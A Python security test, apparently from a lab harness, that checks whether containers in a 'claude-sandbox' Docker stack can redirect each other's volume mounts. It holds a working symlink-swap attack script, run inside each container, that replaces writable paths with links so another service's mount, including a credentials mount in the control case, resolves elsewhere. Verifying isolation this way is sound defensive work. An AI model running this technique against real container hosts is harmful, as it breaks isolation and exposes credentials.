import json
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "level2"))
import lab
from lab import Host, release, say, verdict

lab.log_to(Path(__file__).with_name("results") / "run.log")
VOLUME = "/var/lib/docker/volumes/claude-sandbox-1234/_data"
PLACES = ["state/sessions", "state/runs", "state/volumes", "state/homes", "state/agent", "state/credentials", "state/plugin-data", "state/credproxy", "state/delegation", "workspaces", "data"]
# In each container, as its user: whatever is in what it can write to, at any depth, is replaced by a link to TARGET, relative (from each depth) as a container can write one that stays in the volume; and a link
# under the name of each place, and of each part of one, is put beside. The mount points themselves too, as far as the kernel lets it.
ATTACK = r'''
import json, os, sys
target, names = sys.argv[1], json.loads(sys.argv[2])
did = tried = 0
def link(at, up):
    global did, tried
    tried += 1
    try:
        if os.path.lexists(at):
            os.rename(at, at + ".away%d" % tried)
        os.symlink("../" * up + target, at)
        did += 1
    except OSError:
        pass
mounts = [l.split()[4] for l in open("/proc/self/mountinfo") if l.split()[4].startswith("/home/sandbox/")]
for m in mounts:
    if not os.path.isdir(m) or not os.access(m, os.W_OK):
        continue
    link(m, 1)
    depth = {"homes": 2, "agent": 2, ".agent-workspaces": 1, "claude-sandbox": 1}.get(os.path.basename(m), 2)
    inner = [d for d, _, _ in os.walk(m) if d == m or os.access(d, os.W_OK)][:40]
    for d in sorted(inner, key=len, reverse=True):
        up = depth + (0 if d == m else len(os.path.relpath(d, m).split("/")))
        for n in {*os.listdir(d), *names}:
            if ".away" not in n:
                link(os.path.join(d, n), up)
print(did, tried)
'''
STAND_IN = {"command": ["sleep", "infinity"], "healthcheck": {"disable": True}}


def seen(h):
    """{container: {mount: the place of the volume that it is, by device and inode as its own process sees it}}, of those that run."""
    known = dict(line.split(" ", 1) for line in h.sh(f"cd {VOLUME} && stat -c '%d:%i %n' {' '.join(PLACES)}").splitlines())
    found = {}
    for name, c in h.containers().items():
        ats = [m["Destination"] for m in c["Mounts"] if m["Type"] == "volume"]
        if ats:
            got = h.sh(f"cd /proc/{c['State']['Pid']}/root && stat -c '%d:%i' " + " ".join(f"'.{a}'" for a in ats)).split() if c["State"]["Running"] else ["down: " + c["State"]["Error"][-160:]] * len(ats)
            found[name] = {a.removeprefix("/home/sandbox/"): known.get(g, g) for a, g in zip(ats, got)}
    return found


def tried(what, tag):
    h = Host(f"041-{what}")
    h.level2(tag)
    # the real file, images, users and mounts; the program in each container is asleep, so that what a taken-over one could do is done by hand
    names = [n for n in ("sandbox", "agent", "credentials", "plugin-data", "credproxy", "delegation", "poll", "jobs", "sweep", "orchestrator", "web")]
    own = json.loads(h.sh("cat /etc/claude-sandbox/host.yml"))["services"]
    h.sh("cat >/etc/claude-sandbox/host.yml", input=json.dumps({"services": {**own, **{n: {**own.get(n, {}), **STAND_IN} for n in names}}}))
    _, status, said = h.update()
    assert status == 0, said
    h.sh(f"cd {VOLUME} && for p in {' '.join(PLACES)}; do mkdir -p $p/inner/deeper && echo of-$p >$p/mark; done; chown -R 1234:1235 .; chown root:root .; tar cf /root/fresh.tar .")
    before, wrong, log = seen(h), {}, []
    parts = json.dumps(sorted({x for p in PLACES for x in p.split("/")}))
    for target in PLACES:
        did = {}
        for n in names:
            status, said = h.run(f"docker exec -i claude-sandbox-{n}-1 /opt/venv/bin/python - {target.removeprefix('')} '{parts}'", input=ATTACK)
            did[n] = said.split()[0] if status == 0 else said.strip()[-80:]
        _, out = h.run("docker ps -aq --filter label=com.docker.compose.project=claude-sandbox | xargs -P 12 -n 1 docker restart -t 0 2>&1 | grep -v '^[0-9a-f]*$'")
        after = seen(h)
        changed = {(n, at): f"{before[n][at]} -> {after[n][at]}" for n in before for at in before[n] if after.get(n, {}).get(at) != before[n][at]}
        log.append(f"    links to {target}: put by {did}; mounts that are another: {({' '.join(k): v for k, v in changed.items()}) or 'none'}")
        wrong |= {(target, *k): v for k, v in changed.items()}
        # as it was, for the next one; the directories themselves stay
        h.sh(f"cd {VOLUME} && for p in {' '.join(PLACES)}; do [ -d $p ] && [ ! -L $p ] || {{ rm -rf $p; }}; done; find . -mindepth 1 \\( -type l -o -name '*.away*' \\) -prune -exec rm -rf {{}} + ; tar xf /root/fresh.tar; docker ps -aq --filter label=com.docker.compose.project=claude-sandbox | xargs -P 12 -n 1 docker restart -t 0 >/dev/null")
        if (back := seen(h)) != before:
            before = back if set(back) == set(before) and not any("down" in v for its in back.values() for v in its.values()) else before
    config = json.loads(h.sh("docker compose -f /etc/claude-sandbox/compose.yml config --format json"))
    h.close()
    return before, log, wrong, config


release("main")
release("homes-inside", edit=('\n      - {type: volume, source: stack, target: "/home/sandbox/.local/state/claude-sandbox/agent/homes", volume: {subpath: state/homes, nocopy: true}}\n\n  credentials=\n\n  credentials', "subpath: state/homes=subpath: state/agent/homes"))
with ThreadPoolExecutor(2) as pool:
    a, b = pool.submit(tried, "beside", "main"), pool.submit(tried, "inside", "homes-inside")
    (before, log, wrong, config), (before_b, log_b, wrong_b, _) = a.result(), b.result()
say("=== 1. what each container of the real file has of the volume, the home copies at state/homes")
for n, its in before.items():
    say(f"    {n}: {its}")
say("\n=== 2. by the file: is a place that one container has mounted inside a directory that another can write to?")
mounts = [(n, v["volume"]["subpath"], v.get("read_only", False)) for n, s in config["services"].items() for v in s.get("volumes", []) if v["type"] == "volume"]
inside = [(a, p, b, q) for a, p, ro in mounts for b, q, _ in mounts if not ro and q.startswith(p + "/")]
ok = [verdict(not inside, f"{len(mounts)} mounts of the volume, none inside another: {inside}")]
say("\n=== 3. each container replaces all it can by links to one directory of the volume, then all are started anew")
say("\n".join(log))
ok.append(verdict(not wrong, "no container has another directory mounted than before, for each of the 11 directories"))
say("\n=== 4. the control: the home copies inside state/agent, which the agent service can write to")
say("\n".join(log_b))
led = sorted({(k[1], v) for k, v in wrong_b.items()})
ok.append(verdict(any("sandbox" == n and "credentials" in v for n, v in led), f"the same attack leads the sandbox service's mount elsewhere there: {led[:4]} …"))
say(f"\nVERDICT {'confirmed' if all(ok) else 'NOT confirmed'}")
